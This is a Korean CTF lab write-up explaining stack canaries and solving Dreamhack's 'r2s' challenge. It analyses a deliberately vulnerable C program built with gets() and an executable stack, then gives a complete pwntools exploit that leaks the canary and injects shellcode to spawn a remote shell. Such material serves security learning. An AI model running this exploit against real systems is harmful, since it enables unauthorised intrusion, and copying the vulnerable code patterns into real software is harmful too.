#### 👉 Stack Canary

버퍼 오버플로우로 리턴 주소를 덮어쓰는 공격을 탐지하는 기법

1. 함수 진입(프롤로그): 랜덤 값(카나리)를 스택에 심음
2. 함수 종료(에필로그): 그 카나리 값이 처음 심어둔 값 그대로인지 검사
3. 값이 변했으면 → `__stack_chk_fail` 호출

```c
; 프롤로그 — 카나리 심기
mov    rax, qword ptr fs:[0x28]
mov    qword ptr [rbp-8], rax

; ...

; 에필로그 — 카나리 검사
mov    rax, qword ptr [rbp-8]
sub    rax, qword ptr fs:[0x28]
jne    __stack_chk_fail      ; 다르면 abort
```

#### 우회 방법

1. 정보 유출: 카나리를 leak하여 그대로 복제해서 덮을 수 있음
2. 브루트포스: fork 기반 서버처럼 자식 프로세스가 부모의 카나리를 그대로 상속하는 경우라면 바이트 단위로 맞춰볼 수 있음
3. 카나리를 안 건드리는 공격

### 🔎 코드 분석

---

<img width="1138" height="380" alt="image" src="https://github.com/user-attachments/assets/839e0ce2-a340-4e55-b14c-6ddf995ce502" />


주의해서 볼 점은 NX가 없고 카나리가 있고, PIE와 ASLR 등이 켜져있다는 점이다

셸코드 주입하는 것이 제일 좋아보인다

```c
// Name: r2s.c
// Compile: gcc -o r2s r2s.c -zexecstack

#include <stdio.h>
#include <unistd.h>

void init() {
  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
}

int main() {
  char buf[0x50];

  init();

  printf("Address of the buf: %p\n", buf);
  printf("Distance between buf and $rbp: %ld\n",
         (char*)__builtin_frame_address(0) - buf);

  printf("[1] Leak the canary\n");
  printf("Input: ");
  fflush(stdout);

  read(0, buf, 0x100);
  printf("Your input is '%s'\n", buf);

  puts("[2] Overwrite the return address");
  printf("Input: ");
  fflush(stdout);
  gets(buf);

  return 0;
}

```

코드에서 친절하게 다 알려주고 있음

```c
	printf("Address of the buf: %p\n", buf);
  printf("Distance between buf and $rbp: %ld\n",
         (char*)__builtin_frame_address(0) - buf);
```

`buf`의 주소와 `buf`가 `rbp`에서 떨어진 위치를 이미 출력해주기 때문에 `disass` 할 필요 없다

<img width="1130" height="200" alt="image" src="https://github.com/user-attachments/assets/981860c1-dd90-426d-8ef5-b2a088500bb8" />


```c
	printf("[1] Leak the canary\n");
  printf("Input: ");
  fflush(stdout);

  read(0, buf, 0x100);
  printf("Your input is '%s'\n", buf);
```

버퍼오버플로우 이후에 버퍼를 출력할 수 있기 때문에 `NULL`을 덮어서 카나리까지 한 번에 출력되게 하면 카나리 값을 유출할 수 있다 (또한 보호기법이 의미가 없음)

```c
  puts("[2] Overwrite the return address");
  printf("Input: ");
  fflush(stdout);
  gets(buf);
```

다시 카나리 값까지 생각해서 버퍼오버플로우를 할 수 있다

### 🗡️ 익스플로잇

---

#### 1️⃣ Canary 유출

```python
payload = b'A' * (distance - 8 + 1)

p.sendafter("Input: ", payload)
p.recvuntil(payload)

canary = b'\x00' + p.recvn(7)
print(canary)
```

카나리의 첫 바이트인 널바이트를 덮어씌웠기 때문에 맨 앞에 널바이트를 붙여준다

#### 2️⃣ 셸코드 주입

```python
payload = shellcode
payload += b'A' * (distance - len(shellcode) - 8)
payload += canary+ b'B'*8
payload += p64(buf)
```

버퍼 주소를 주니까, 버퍼 주소의 처음에 shellcode를 삽입하고 buf 주소로 RET 주소를 덮어씌우자

```python
from pwn import *

p = remote('host3.dreamhack.games', 18071)

context.arch = 'amd64'

shellcode = asm(shellcraft.sh())

p.recvuntil(b'buf: ')
buf = int(p.recvline()[:-1], 16)

p.recvuntil(b'rbp: ')
distance = int(p.recvline()[:-1])

print(buf, distance)

payload = b'A' * (distance - 8 + 1)

p.sendafter("Input: ", payload)
p.recvuntil(payload)

canary = b'\x00' + p.recvn(7)
print(canary)

payload = shellcode
payload += b'A' * (distance - len(shellcode) - 8)
payload += canary+ b'B'*8
payload += p64(buf)

p.sendlineafter("Input: ", payload)

p.interactive()
```

